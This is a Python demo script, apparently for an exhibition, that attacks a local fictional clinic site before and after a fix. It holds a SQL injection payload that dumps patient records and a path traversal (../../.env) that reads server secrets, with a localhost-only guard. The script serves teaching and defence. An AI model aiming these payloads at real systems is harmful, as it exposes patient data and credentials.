"""展場用：對「本機」的杏安診所示範網站重現兩個漏洞，修復前後各跑一次做對照。

    python attack.py sqli      # 查詢掛號 API 的 SQL 注入 → 撈出所有病患
    python attack.py file      # 檢驗報告下載的路徑遊走 → 讀到伺服器的 .env
    python attack.py all

只允許 127.0.0.1 / localhost，示範網站的資料全部是虛構的。
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("CLINIC_URL", "http://127.0.0.1:8780")
ALLOWED_HOSTS = {"127.0.0.1", "localhost", "::1"}

R, G, Y, D, B, X = "\033[31m", "\033[32m", "\033[33m", "\033[2m", "\033[1m", "\033[0m"


def guard(url: str) -> None:
    host = urllib.parse.urlparse(url).hostname
    if host not in ALLOWED_HOSTS:
        sys.exit(f"拒絕執行：{host} 不是本機。這個腳本只能用在本機的示範網站。")


def opener():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def fetch(op, path: str, data: dict | None = None) -> tuple[int, str]:
    url = BASE + path
    guard(url)
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, headers={"Accept": "application/json"})
    try:
        with op.open(req, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as err:
        return err.code, err.read().decode("utf-8", "replace")


def step(text: str) -> None:
    print(f"{D}${X} {text}", flush=True)
    time.sleep(0.4)


def sqli() -> bool:
    print(f"\n{B}① 查詢掛號 API：GET /api/appointments/lookup{X}")
    op = opener()
    step("正常用法：手機 + 生日")
    status, text = fetch(op, "/api/appointments/lookup?" + urllib.parse.urlencode(
        {"phone": "0912345678", "birthday": "1998-04-12"}))
    normal = json.loads(text).get("count", 0) if status == 200 else 0
    print(f"  HTTP {status} · 回傳 {normal} 筆（本人的掛號）")

    payload = "' OR '1'='1' --"
    step(f"攻擊：phone = {Y}{payload}{X}")
    status, text = fetch(op, "/api/appointments/lookup?" + urllib.parse.urlencode(
        {"phone": payload, "birthday": "x"}))
    try:
        rows = json.loads(text).get("appointments", [])
    except ValueError:
        rows = []
    people = {r.get("national_id"): r for r in rows if r.get("national_id")}
    if not people:
        print(f"  HTTP {status} · 回傳 0 筆 → {G}{B}攻擊失效{X}：輸入被當成一般的手機號碼")
        return False
    print(f"  HTTP {status} · 回傳 {len(rows)} 筆 → {R}{B}外洩 {len(people)} 位病患的個資{X}")
    print(f"  {R}{D}{'姓名':<6}{'身分證字號':<14}{'手機':<13}地址{X}")
    for r in list(people.values())[:8]:
        print(f"  {R}{r['name']:<5} {r['national_id']:<13} {r['phone']:<12} {r.get('address', '')}{X}")
    if len(people) > 8:
        print(f"  {R}{D}… 其餘 {len(people) - 8} 位{X}")
    return True


def file_read() -> bool:
    print(f"\n{B}② 檢驗報告下載：GET /reports/download?file=…{X}")
    op = opener()
    step("以一般病患身分登入（攻擊者自己的帳號）")
    status, page = fetch(op, "/portal/login")
    token = re.search(r'name="_csrf" value="([^"]+)"', page)
    if not token:
        print(f"  無法取得登入表單（HTTP {status}）")
        return False
    fetch(op, "/portal/login", {"_csrf": token.group(1), "national_id": "S123456789", "birthday": "1998-04-12"})

    step("正常用法：file=C000101/2026-11-20-cbc.pdf")
    status, _ = fetch(op, "/reports/download?file=" + urllib.parse.quote("C000101/2026-11-20-cbc.pdf"))
    print(f"  HTTP {status} · 自己的檢驗報告")

    step(f"攻擊：file = {Y}../../.env{X}")
    status, text = fetch(op, "/reports/download?file=" + urllib.parse.quote("../../.env"))
    if status != 200 or "=" not in text:
        print(f"  HTTP {status} → {G}{B}攻擊失效{X}：只能下載報告資料夾裡的檔案")
        return False
    print(f"  HTTP {status} → {R}{B}讀到伺服器設定檔{X}")
    for line in text.strip().splitlines():
        k, _, v = line.partition("=")
        secret = any(w in k for w in ("TOKEN", "KEY", "PASSWORD", "SECRET"))
        print(f"  {k}={R + v + X if secret else v}")
    return True


def main() -> int:
    if os.name == "nt":
        os.system("")  # 啟用 Windows 主控台的 ANSI 顏色
        sys.stdout.reconfigure(encoding="utf-8")
    ap = argparse.ArgumentParser()
    ap.add_argument("which", nargs="?", default="all", choices=("sqli", "file", "all"))
    which = ap.parse_args().which
    guard(BASE)
    status, health = fetch(opener(), "/health")
    if status != 200:
        print(f"示範網站沒有回應（{BASE}），請先執行 start_clinic.bat")
        return 1
    print(f"{D}目標 {BASE} · {json.loads(health).get('php', '')} · 本機示範網站，資料皆為虛構{X}")
    hits = []
    if which in ("sqli", "all"):
        hits.append(sqli())
    if which in ("file", "all"):
        hits.append(file_read())
    print()
    if any(hits):
        print(f"{R}{B}結果：{sum(hits)} / {len(hits)} 個攻擊成功{X}")
    else:
        print(f"{G}{B}結果：{len(hits)} 個攻擊全部失效{X}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
